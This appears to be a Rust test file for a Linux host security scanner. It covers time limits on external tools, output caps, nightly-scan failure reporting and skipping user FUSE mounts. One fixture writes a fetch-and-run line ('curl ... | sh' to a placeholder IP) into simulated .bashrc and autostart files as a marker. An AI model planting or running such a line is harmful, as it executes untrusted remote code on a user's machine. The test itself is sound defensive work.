//! Nothing may hold up a scan forever: tools that leave processes behind, nightly runs that did not
//! finish, and file systems whose answers a user controls. (`scripts/fuse-test.sh` tests the last
//! with a real FUSE mount that never answers.)
#![allow(clippy::disallowed_methods)] // tests start programs of their own

use scanner::external_tools::{run_capture, run_limited};
use scanner::sys::user_fuse_mounts;
use scanner::{run_scan, Config, ModuleId, Report, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::symlink;
use std::path::Path;
use std::process::Command;
use std::time::{Duration, Instant};

fn write(root: &Path, path: &str, text: &str) {
    let full = root.join(path.trim_start_matches('/'));
    fs::create_dir_all(full.parent().expect("parent")).expect("mkdir");
    fs::write(full, text).expect("write");
}

fn sh(script: &str, timeout: u64) -> (scanner::external_tools::CmdOutput, Duration) {
    let start = Instant::now();
    let out = run_capture(Path::new("/bin/sh"), &["-c", script], timeout).expect("run");
    (out, start.elapsed())
}

/// Is the process `pid` still running (not just waiting to be reaped)?
fn running(pid: &str) -> bool {
    std::thread::sleep(Duration::from_millis(200));
    fs::read_to_string(format!("/proc/{pid}/stat")).is_ok_and(|s| !s.contains(") Z "))
}

#[test]
fn a_time_limit_stops_what_the_tool_started_too() {
    // the child holds the pipes open long after the tool is stopped
    let (out, took) = sh("sleep 60 & echo $!; sleep 60", 1);
    assert!(out.timed_out && out.status.is_none(), "{out:?}");
    assert!(took < Duration::from_secs(20), "{took:?}");
    assert!(!running(out.stdout.trim()), "the child was left running");
}

#[test]
fn what_a_finished_tool_leaves_behind_is_stopped() {
    let (out, took) = sh("sleep 60 & echo $!", 60);
    assert!(!out.timed_out && out.unfinished && out.status.is_none(), "{out:?}");
    assert!(took < Duration::from_secs(20), "{took:?}");
    assert!(!running(out.stdout.trim()));
}

#[test]
fn a_child_that_leaves_the_group_is_stopped_too() {
    let (out, took) = sh("setsid sleep 60 & echo $!", 60);
    assert!(out.unfinished && out.status.is_none(), "{out:?}");
    assert!(took < Duration::from_secs(25), "{took:?}");
    assert!(!running(out.stdout.trim()), "setsid");
}

#[test]
fn nothing_a_tool_started_outlives_its_time_limit() {
    // a process of our own, which is not the tool's business
    let mut ours = Command::new("sleep").arg("60").spawn().expect("sleep");
    // timeout creates its own process group; the others lose their parent, and one its environment too
    let script = "timeout 60 sleep 60 & echo $!; \
        sh -c 'setsid sleep 60 >/dev/null 2>&1 & echo $!'; \
        env -i /bin/sh -c '/usr/bin/setsid /bin/sleep 60 >/dev/null 2>&1 & echo $!'; \
        sleep 60";
    let (out, took) = sh(script, 1);
    assert!(out.timed_out && took < Duration::from_secs(20), "{out:?} {took:?}");
    let started: Vec<&str> = out.stdout.split_whitespace().collect();
    assert_eq!(started.len(), 3, "{out:?}");
    for pid in started {
        assert!(!running(pid), "{pid}: {}", fs::read_to_string(format!("/proc/{pid}/cmdline")).unwrap_or_default());
    }
    assert!(ours.try_wait().expect("wait").is_none(), "our own process was left alone");
    ours.kill().expect("kill");
    ours.wait().expect("wait");
}

#[test]
fn output_has_a_limit() {
    let out =
        run_limited(Path::new("/bin/sh"), &["-c", "head -c 3000000 /dev/zero; echo done >&2"], 30, 1000).expect("run");
    assert!(out.cut && out.status.is_none() && !out.timed_out, "{}", out.reason());
    assert_eq!((out.stdout.len(), out.stderr.as_str()), (1000, "done\n"));
    let whole = run_limited(Path::new("/bin/sh"), &["-c", "echo all"], 30, 1000).expect("run");
    assert_eq!((whole.status, whole.stdout.as_str(), whole.cut, whole.unfinished), (Some(0), "all\n", false, false));
}

#[test]
fn ordinary_tools_end_cleanly() {
    for (tool, args) in [
        ("ps", &["-e", "-o", "pid="][..]),
        ("ss", &["-H", "-l", "-n", "-t", "-u"]),
        ("journalctl", &["--no-pager", "-q", "-n", "5"]),
        ("busctl", &["--user", "list", "--no-pager"]),
        ("systemctl", &["list-units", "--no-pager", "--plain"]),
    ] {
        let Some(program) = scanner::external_tools::find_binary(tool) else { continue };
        let start = Instant::now();
        let out = run_capture(&program, args, 60).expect(tool);
        assert!(!out.timed_out && !out.cut && !out.unfinished, "{tool}: {}", out.reason());
        assert!(start.elapsed() < Duration::from_secs(5), "{tool} waited for something");
    }
}

#[test]
fn the_report_says_that_the_previous_nightly_scan_did_not_finish() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path().join("root");
    write(&root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    let mark = dir.path().join("state/scan-running");
    let report = dir.path().join("report.txt");
    let scan = || {
        let status = Command::new(env!("CARGO_BIN_EXE_scanner"))
            .args(["--cli", "--no-sudo", "--no-auto-baseline", "--modules", "kernel", "--root"])
            .arg(&root)
            .arg("--nightly-mark")
            .arg(&mark)
            .arg("--output")
            .arg(&report)
            .output()
            .expect("scan");
        (fs::read_to_string(&report).unwrap_or_default(), status)
    };
    let (first, _) = scan();
    assert!(!first.is_empty() && !first.contains("did not finish"));
    assert!(!mark.exists(), "removed once the report is written");
    // a run that fails before its report leaves its mark (a whitelist that cannot be read is not
    // such a failure: the nightly run goes on with the defaults and says so)
    let failed = Command::new(env!("CARGO_BIN_EXE_scanner"))
        .args(["--cli", "--no-sudo", "--root", "/nonexistent/root", "--nightly-mark"])
        .arg(&mark)
        .output()
        .expect("run");
    assert_eq!(failed.status.code(), Some(3));
    assert!(mark.exists());
    let (second, run) = scan();
    let top: Vec<&str> = second.lines().take(5).collect();
    assert!(top.iter().any(|l| l.contains("the previous nightly scan did not finish")), "{top:?}");
    assert!(second.contains("INT-SCAN-UNFINISHED"));
    assert!(String::from_utf8_lossy(&run.stderr).contains("did not finish"), "also in the service's log");
    assert!(!mark.exists());
    // the JSON report has it near the top
    let mut json = Report::default();
    json.previous_scan_unfinished("2026-01-01 03:30:00 +0000");
    let text = json.to_json().expect("json");
    assert!(text.find("did not finish").expect("said") < text.find("\"findings\"").expect("findings"));
    assert!(json.to_html().contains("Warning: the previous nightly scan did not finish"));
    assert_eq!(json.findings[0].severity, Severity::Medium);
}

#[test]
fn only_fuse_mounts_of_users_are_left_alone() {
    let table = "36 35 98:0 / / rw - ext4 /dev/sda1 rw\n\
        90 36 0:72 / /home/anna/my\\040files rw,nosuid shared:1 - fuse.sshfs anna@host: rw,user_id=1000,group_id=1000,allow_other\n\
        95 36 0:77 / /media/bo/disk rw - fuseblk /dev/sdc1 rw,user_id=1001,group_id=1001\n\
        91 36 0:73 / /home/bo/x rw - fuse bo rw,user_id=1001,group_id=1001\n\
        92 36 0:74 / /mnt/disk rw - fuseblk /dev/sdb1 rw,user_id=0,group_id=0\n\
        93 36 0:75 / /srv/share rw - fuse.sshfs root@host: rw,user_id=0,group_id=0\n\
        94 36 0:76 / /sys/fs/fuse/connections rw - fusectl fusectl rw\n";
    assert_eq!(
        user_fuse_mounts(table),
        [
            ("/home/anna/my files".to_string(), 1000),
            ("/media/bo/disk".to_string(), 1001),
            ("/home/bo/x".to_string(), 1001)
        ]
    );
}

#[test]
fn nothing_in_a_users_fuse_mount_is_looked_at() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/etc/fuse.conf", "# user_allow_other is off here\n#user_allow_other\n");
    write(root, "/proc/self/mountinfo", "90 80 0:99 / /home/anna/mnt rw - fuse.x x rw,user_id=1000,group_id=1000\n");
    // behind the mount, as the FUSE program would show it
    for path in ["/home/anna/mnt/.bashrc", "/home/anna/mnt/sub/deep", "/home/anna/mnt/.config/autostart/x.desktop"] {
        write(root, path, "curl http://198.51.100.7/INSIDE | sh\n");
    }
    write(root, "/home/anna/beside", "beside\n");
    symlink(root.join("home/anna/mnt/.bashrc"), root.join("home/anna/.bashrc")).expect("link");
    symlink("mnt/sub", root.join("home/anna/way")).expect("link");
    let sys = SysRoot::new(root);
    for path in ["/home/anna/mnt/.bashrc", "/home/anna/.bashrc", "/home/anna/way/deep"] {
        assert!(sys.read_string(path).is_err(), "{path}");
        assert!(sys.metadata(path).is_err(), "{path}");
        assert!(!sys.may_read(path), "{path}");
    }
    // the link itself is the user's file, not the FUSE program's
    assert!(sys.symlink_metadata("/home/anna/.bashrc").is_ok_and(|m| m.file_type().is_symlink()));
    assert!(sys.read_link("/home/anna/.bashrc").is_some());
    assert!(sys.read_link("/home/anna/mnt/sub/deep").is_none() && !sys.exists("/home/anna/mnt/sub"));
    assert!(sys.dir_names("/home/anna/mnt").is_empty());
    assert!(sys.canonicalize_real(&root.join("home/anna/way")).is_err());
    assert_eq!(sys.read_string("/home/anna/beside").expect("beside"), "beside\n");
    let walked: Vec<String> =
        sys.walk(&root.join("home")).filter_map(|e| e.ok()).map(|e| sys.display(e.path())).collect();
    assert!(
        walked.iter().any(|p| p == "/home/anna/beside") && walked.iter().all(|p| !p.starts_with("/home/anna/mnt")),
        "{walked:?}"
    );
    assert_eq!(sys.walk(&root.join("home/anna/way")).count(), 0, "a walk that starts inside goes nowhere");
    assert_eq!(sys.take_read_log().fuse.keys().collect::<Vec<_>>(), ["/home/anna/mnt"]);

    let options = ScanOptions {
        modules: vec![ModuleId::Persistence, ModuleId::FsPerms, ModuleId::Kernel],
        ..ScanOptions::default()
    };
    let report = run_scan(&sys, &Config::default(), &options, &|_| {});
    assert!(report.findings.iter().all(|f| !f.evidence.contains("INSIDE")));
    assert!(
        report.notes.iter().any(|n| n.contains("/home/anna/mnt is a FUSE file system that user anna mounted")),
        "{:?}",
        report.notes
    );
    assert!(!report.has_rule("KERN-FUSE-ALLOW-OTHER"));
    write(root, "/etc/fuse.conf", "mount_max = 100\n  user_allow_other  # for sshfs\n");
    let report = run_scan(&SysRoot::new(root), &Config::default(), &options, &|_| {});
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "KERN-FUSE-ALLOW-OTHER").collect();
    assert!(found.len() == 1 && found[0].severity == Severity::Low);
}

#[test]
fn a_walk_asks_before_it_opens_and_goes_as_deep_as_told() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    for path in ["/t/a/b/c/file", "/t/skip/file", "/t/z"] {
        write(root, path, "x");
    }
    // a link inside the root (an absolute target would be read as a path under it)
    symlink("a", root.join("t/link")).expect("link");
    // a folder that cannot be opened: an error only if the walk tries
    write(root, "/t/closed/file", "x");
    use std::os::unix::fs::PermissionsExt;
    fs::set_permissions(root.join("t/closed"), fs::Permissions::from_mode(0o000)).expect("mode");
    let sys = SysRoot::new(root);
    let shown = |walk: scanner::walk::Walk| {
        let mut found: Vec<String> =
            walk.map(|e| e.map(|e| sys.display(e.path())).unwrap_or_else(|_| "error".into())).collect();
        found.sort();
        found
    };
    let found = shown(sys.walk(&root.join("t")).filter_entry(|e| e.file_name() != "skip" && e.file_name() != "closed"));
    assert_eq!(found, ["/t", "/t/a", "/t/a/b", "/t/a/b/c", "/t/a/b/c/file", "/t/link", "/t/z"]);
    assert_eq!(shown(sys.walk(&root.join("t/a")).max_depth(1)), ["/t/a", "/t/a/b"]);
    // the start may be a link
    assert_eq!(shown(sys.walk(&root.join("t/link")).max_depth(1)), ["/t/link", "/t/link/b"]);
    let mut ordered = sys.walk(&root.join("t/a")).sort_by_name(|a, b| a.cmp(b));
    ordered.next();
    ordered.next();
    ordered.skip_current_dir();
    assert!(ordered.next().is_none(), "b was not entered");
    if !scanner::sys::is_root() {
        assert!(shown(sys.walk(&root.join("t"))).contains(&"error".to_string()));
    }
    fs::set_permissions(root.join("t/closed"), fs::Permissions::from_mode(0o755)).expect("mode");
}

#[test]
fn mounts_are_known_by_their_ids() {
    let table = "36 35 98:0 / / rw - ext4 /dev/sda1 rw\n\
        90 36 0:72 / /home/anna/x rw - fuse.sshfs anna@host: rw,user_id=1000,group_id=1000\n\
        93 36 0:75 / /srv/share rw - fuse.sshfs root@host: rw,user_id=0,group_id=0\n\
        broken line\n";
    assert_eq!(scanner::sys::user_fuse_mounts_by_id(table), [(90, "/home/anna/x".to_string(), 1000)]);
    assert_eq!(scanner::sys::mount_ids(table).into_iter().collect::<Vec<_>>(), [36, 90, 93]);
    // the id of a handle's mount, asked without a request to its file system: the same within one
    // file system, different on another mount, and listed in the running system's table
    let dir = tempfile::tempdir().expect("tempdir");
    fs::create_dir(dir.path().join("sub")).expect("mkdir");
    let find = |p: &Path| scanner::sys::find_file(p).expect("find");
    let Some(here) = scanner::sys::mount_of(&find(dir.path())) else { return };
    assert_eq!(scanner::sys::mount_of(&find(&dir.path().join("sub"))), Some(here));
    let proc = scanner::sys::mount_of(&find(Path::new("/proc"))).expect("proc");
    assert_ne!(proc, here);
    let own = fs::read_to_string("/proc/self/mountinfo").expect("mountinfo");
    assert!(scanner::sys::mount_ids(&own).contains(&proc));
}

#[test]
fn a_mount_table_is_known_cut_or_unavailable() {
    use scanner::sys::{read_mount_table, TableState, LARGE_READ};
    // a table that is read whole
    let dir = tempfile::tempdir().expect("tempdir");
    let path = dir.path().join("mountinfo");
    fs::write(&path, "30 1 8:1 / / rw - ext4 /dev/sda1 rw\n").expect("write");
    let (text, state) = read_mount_table(fs::File::open(&path));
    assert_eq!((state, text.lines().count()), (TableState::Known, 1));
    // one that cannot be read: an empty table says nothing about FUSE
    let (text, state) = read_mount_table(fs::File::open(dir.path().join("none")));
    assert_eq!((state, text.is_empty()), (TableState::Unavailable, true));
    // one that goes on past what is read
    let (text, state) = read_mount_table(fs::File::open("/dev/zero"));
    assert_eq!((state, text.len() as u64), (TableState::Incomplete, LARGE_READ));
}

#[test]
fn a_file_in_a_fuse_file_system_is_not_opened_whatever_the_tables_say() {
    // an ordinary file is no FUSE file system, and is opened
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/x", "x");
    let sys = scanner::SysRoot::new(dir.path());
    assert!(sys.read_string("/etc/x").is_ok());
    let found = scanner::sys::find_file(&dir.path().join("etc/x")).expect("find");
    assert!(!scanner::sys::is_fuse(&found));
}

#[test]
fn a_listing_that_fails_is_not_an_empty_folder() {
    let dir = tempfile::tempdir().expect("tempdir");
    let sys = scanner::SysRoot::new(dir.path());
    fs::create_dir_all(dir.path().join("etc/empty")).expect("mkdir");
    write(dir.path(), "/etc/file", "x");
    assert_eq!(sys.dir_names_checked("/etc/empty").expect("listed"), Vec::<String>::new());
    assert_eq!(sys.dir_names_checked("/etc/missing").expect_err("not there").kind(), std::io::ErrorKind::NotFound);
    assert!(sys.dir_names_checked("/etc/file").is_err(), "a file is not a folder");
}
